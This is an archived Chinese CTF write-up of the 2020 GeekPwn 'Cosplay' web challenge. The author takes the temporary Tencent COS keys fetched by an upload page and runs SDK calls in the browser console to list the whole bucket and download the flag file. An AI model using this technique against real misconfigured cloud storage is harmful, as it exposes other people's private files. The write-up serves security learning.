---
title: 2020GeekPwn-Cosplay题解
author: Jesen
blog_name: Jesen's Blog
blog_url: https://jesen.ddwhm.com/
source_url: https://jesen.ddwhm.com/2020/07/12/2020geekpwn-cosplay
published_at: '2020-07-12'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Jesen
- Jesen's Blog
- ctf
- writeups
- web
- 渗透
- 渗透测试
summary: 2020GeekPwn-Cosplay题解打开即可看到上传页面， 按照惯例查看源代码企图获取提示，前半部分不需要看，那是腾讯COS的JSSDK部分。 （至于为什么这么觉得，完全是看了下半部分推测出来的。下半部分是jssdk的上传文件功能，此页面并没有引入其他js，所以上面的复杂混淆代码一定是cos的sdk。）
  可以看到...
license: 版权归原作者所有
content_hash: sha256:bd6fbc9f58921798dd78c5bba00a318be76cec53885430f8cc625dd21f9fc5f1
---

> **原文标题**：2020GeekPwn-Cosplay题解
> **作者 / 博客**：Jesen（[Jesen's Blog](https://jesen.ddwhm.com/)）
> **原文链接**：<https://jesen.ddwhm.com/2020/07/12/2020geekpwn-cosplay>
> **发布日期**：2020-07-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

打开即可看到上传页面，

![image-20200712223923626](./images/01.webp)

按照惯例查看源代码企图获取提示，前半部分不需要看，那是腾讯COS的JSSDK部分。

（至于为什么这么觉得，完全是看了下半部分推测出来的。下半部分是jssdk的上传文件功能，此页面并没有引入其他js，所以上面的复杂混淆代码一定是cos的sdk。）

可以看到：

![image-20200712224128098](./images/02.png)

初始化实例，获取临时的key用来上传。

先看sdk的文档（参考：<https://cloud.tencent.com/document/product/436/11459），发现有了key之后就可以查看cos里面的具体文件，在控制台执行即可。>

具体的流程为：

1. 随便上传一个文件，让js获取到tempkey。
2. 控制台执行代码即可查看所有文件。

```javascript
// 查询对象列表
cos.getBucket({
    Bucket: Bucket, /* 必须 */
    Region: Region,     /* 存储桶所在地域，必须字段 */
    Prefix: '',           /* 非必须 */
}, function(err, data) {
    console.log(err || data.Contents);
});
```

可以看到：

![image-20200712224518339](./images/03.webp)

一看就是flag了。

调用文件下载api即可查看文件：

```javascript
//文件下载
cos.getObject({
    Bucket: Bucket, /* 必须 */
    Region: Region,     /* 存储桶所在地域，必须字段 */
    Key: 'f1L9@/flag.txt',              /* 必须 */
}, function(err, data) {
    console.log(err || data.Body);
});
```

![image-20200712224705621](./images/04.webp)

成功得到flag。
